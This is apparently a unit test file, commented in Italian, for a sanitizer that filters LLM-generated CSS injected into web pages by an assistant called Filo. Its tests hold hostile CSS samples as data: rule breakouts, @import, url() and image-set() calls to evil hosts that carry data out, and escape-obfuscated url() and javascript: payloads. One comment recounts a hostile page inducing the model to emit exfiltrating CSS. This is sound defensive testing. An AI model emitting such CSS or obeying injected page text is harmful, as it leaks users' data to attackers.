// Unit test per src/shared/pageRestyle.js — sanificazione del CSS che Filo
// inietta nella pagina su richiesta in chat (#185, "scrivi in grassetto tutti i
// titoli"). Il CSS arriva da un LLM: questo modulo è la barriera di sicurezza
// che impedisce iniezioni (graffe per uscire dalla regola, @import/url() per
// caricare risorse esterne, markup). Gli assert verificano il SUCCESSO (le
// regole legittime passano e producono il CSS giusto) E il blocco (le regole
// pericolose vengono scartate, non "aggiustate").

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

const require = createRequire(import.meta.url);
const __dirname = dirname(fileURLToPath(import.meta.url));
require(join(__dirname, '..', '..', 'src', 'shared', 'pageRestyle.js'));

const R = globalThis.SN_PAGE_RESTYLE;

test('il modulo si registra su globalThis con la sua API', () => {
  assert.ok(R);
  assert.equal(typeof R.normalizeRules, 'function');
  assert.equal(typeof R.buildCss, 'function');
});

test('"scrivi in grassetto tutti i titoli" → CSS valido sui titoli', () => {
  const rules = R.normalizeRules({
    descrizione: 'titoli in grassetto',
    regole: [{ selettore: 'h1,h2,h3,h4,h5,h6', css: 'font-weight: 700' }],
  });
  assert.equal(rules.length, 1);
  assert.equal(rules[0].selector, 'h1,h2,h3,h4,h5,h6');
  assert.match(rules[0].css, /font-weight:\s*700;/);
  // buildCss aggiunge !important: l'estetica chiesta dall'utente deve vincere
  // sugli stili del sito (insertCSS inietta a livello user-agent, piu' basso).
  const css = R.buildCss(rules);
  assert.equal(css, 'h1,h2,h3,h4,h5,h6 { font-weight: 700 !important; }');
});

test('accetta i sinonimi che un LLM può produrre (selector/style, rules)', () => {
  const a = R.normalizeRules({ rules: [{ selector: 'a', style: 'color: red' }] });
  assert.equal(a.length, 1);
  assert.equal(a[0].selector, 'a');
  assert.match(a[0].css, /color:\s*red;/);
});

test('normalizza una singola regola passata come oggetto azione "piatto"', () => {
  const a = R.normalizeRules({ selettore: 'p', css: 'font-size: 20px' });
  assert.equal(a.length, 1);
  assert.equal(a[0].selector, 'p');
});

test('toglie una coppia di graffe esterne che l\'LLM ha incluso per errore', () => {
  const a = R.normalizeRules({ selettore: 'p', css: '{ font-size: 20px }' });
  assert.equal(a.length, 1);
  assert.equal(a[0].css, 'font-size: 20px;');
});

test('SICUREZZA: scarta le dichiarazioni con graffe (tentativo di breakout)', () => {
  // "color:red} body{display:none" proverebbe a chiudere la regola e iniettarne
  // un'altra che nasconde tutta la pagina. Deve essere scartata, non applicata.
  const a = R.normalizeRules({ selettore: 'h1', css: 'color:red} body{display:none' });
  assert.equal(a.length, 0);
});

test('SICUREZZA: scarta @import (caricamento di CSS esterno)', () => {
  assert.equal(R.normalizeRules({ selettore: 'h1', css: '@import "http://evil/x.css"' }).length, 0);
});

test('SICUREZZA: scarta url() (richiesta di rete dal CSS)', () => {
  assert.equal(R.normalizeRules({ selettore: 'body', css: 'background: url(http://evil/beacon.gif)' }).length, 0);
});

test('SICUREZZA: scarta image-set() e src() con l\'indirizzo come stringa nuda (#587)', () => {
  for (const css of [
    'background-image: image-set("https://evil.example/c?d=segreto" 1x)',
    'background-image: -webkit-image-set("https://evil.example/c" 1x)',
    'list-style-image: image-set(\'https://evil.example/c\' 1x)',
    'background-image: src("https://evil.example/c")',
  ]) {
    assert.equal(R.normalizeRules({ selettore: 'body', css }).length, 0, css);
  }
});

test('SICUREZZA: scarta url() camuffato con escape CSS (\\75rl, ur\\6c) — bypass del filtro', () => {
  // Il browser decodifica gli escape CSS: "\75rl(" e "ur\6c(" diventano "url(",
  // quindi partirebbe comunque una richiesta di rete verso l'attaccante. Se il
  // filtro cercasse solo la sottostringa letterale "url(", queste passerebbero.
  // Devono essere scartate (né in normalizeRules né nel CSS finale di buildCss).
  const a = R.normalizeRules({ selettore: 'body', css: 'background: \\75rl(https://evil.example/beacon.gif)' });
  assert.equal(a.length, 0);
  assert.equal(R.buildCss(a), '');
  const b = R.normalizeRules({ selettore: 'body', css: 'background: ur\\6c(https://evil.example/beacon.gif)' });
  assert.equal(b.length, 0);
  // escape a 6 cifre + eventuale spazio di terminazione
  const c = R.normalizeRules({ selettore: 'body', css: 'background: \\000075rl(https://evil.example/x.gif)' });
  assert.equal(c.length, 0);
  // anche altri token vietati camuffati con escape (@import, javascript:) via backslash
  assert.equal(R.normalizeRules({ selettore: 'a', css: 'behavior: \\6a\\61vascript:alert(1)' }).length, 0);
});

test('SICUREZZA: un backslash qualunque nel selettore fa scartare la regola', () => {
  assert.equal(R.normalizeRules({ selettore: 'body\\75', css: 'color: red' }).length, 0);
});

test('SICUREZZA: scarta selettori con markup o graffe', () => {
  assert.equal(R.normalizeRules({ selettore: 'h1 <script>', css: 'color:red' }).length, 0);
  assert.equal(R.normalizeRules({ selettore: 'h1 { x', css: 'color:red' }).length, 0);
});

test('scarta dichiarazioni senza alcuna coppia prop:valore', () => {
  assert.equal(R.normalizeRules({ selettore: 'h1', css: 'garbage senza due punti' }).length, 0);
});

test('scarta regole con selettore o css vuoti', () => {
  assert.equal(R.normalizeRules({ selettore: '', css: 'color:red' }).length, 0);
  assert.equal(R.normalizeRules({ selettore: 'h1', css: '' }).length, 0);
});

test('più regole valide vengono tutte mantenute, le invalide filtrate', () => {
  const a = R.normalizeRules({
    rules: [
      { selettore: 'h1', css: 'color: blue' },
      { selettore: 'a', css: '@import x' },        // scartata
      { selettore: 'p', css: 'line-height: 1.6' },
    ],
  });
  assert.equal(a.length, 2);
  assert.deepEqual(a.map((r) => r.selector), ['h1', 'p']);
});

test('buildCss vuoto quando non c\'è nulla di valido (Filo non inietta nulla)', () => {
  assert.equal(R.buildCss(R.normalizeRules({ selettore: 'h1', css: '@import evil' })), '');
  assert.equal(R.buildCss(R.normalizeRules({})), '');
});

// #533 (decimo giro di verifica) — il divieto di andare in rete era scritto
// sulla PAROLA `url(`, e una pagina ostile faceva scrivere al modello
// `image-set("https://…")`, che fa la stessa cosa e passava liscio: il foglio
// di stile iniettato portava fuori quello che Filo aveva appena letto. Adesso
// la regola è una lista di funzioni AMMESSE: qui sotto stanno le scritture
// equivalenti, perché una lista di vietate non finisce mai.
test('SICUREZZA: nessuna scrittura che porti il CSS in rete supera il filtro', () => {
  const fuori = [
    'background-image: url(http://evil/x.gif)',
    'background-image: image-set("https://evil/x?d=IBAN" 1x)',
    'background-image: -webkit-image-set("https://evil/x" 1x)',
    'background-image: src("https://evil/x")',
    'cursor: image-set("https://evil/c.png" 1x), auto',
    'list-style-image: image-set("https://evil/b.png" 1x)',
    'background-image: -webkit-cross-fade(image-set("https://evil/x" 1x), red, 50%)',
    'border-image-source: image-set("https://evil/x" 1x)',
    'width: expression(alert(1))',
    '-moz-binding: image-set("https://evil/x" 1x)',
  ];
  for (const css of fuori) {
    assert.equal(R.normalizeRules({ selettore: 'body', css }).length, 0, css);
    assert.equal(R.buildCss(R.normalizeRules({ selettore: 'body', css })), '', css);
  }
});

test('SICUREZZA: un selettore che è un at-rule non diventa un blocco @font-face', () => {
  assert.equal(R.normalizeRules({ selettore: '@font-face', css: 'font-family: x; src: local(y)' }).length, 0);
  assert.equal(R.normalizeRules({ selettore: '@media all', css: 'color: red' }).length, 0);
});

test('l\'estetica vera continua a passare: colori, gradienti, calc, trasformazioni, filtri', () => {
  const dentro = [
    'color: rgb(200, 30, 30)',
    'background: linear-gradient(#fff, #000)',
    'background: -webkit-linear-gradient(#fff, #000)',
    'font-size: calc((1rem + 2px) * 1.2)',
    'transform: translateY(2px) rotate(3deg)',
    'filter: drop-shadow(0 1px 2px rgba(0, 0, 0, 0.3))',
    'color: var(--sn-text)',
    'transition: opacity 200ms cubic-bezier(0.4, 0, 0.2, 1)',
  ];
  for (const css of dentro) {
    assert.equal(R.normalizeRules({ selettore: 'p', css }).length, 1, css);
  }
});
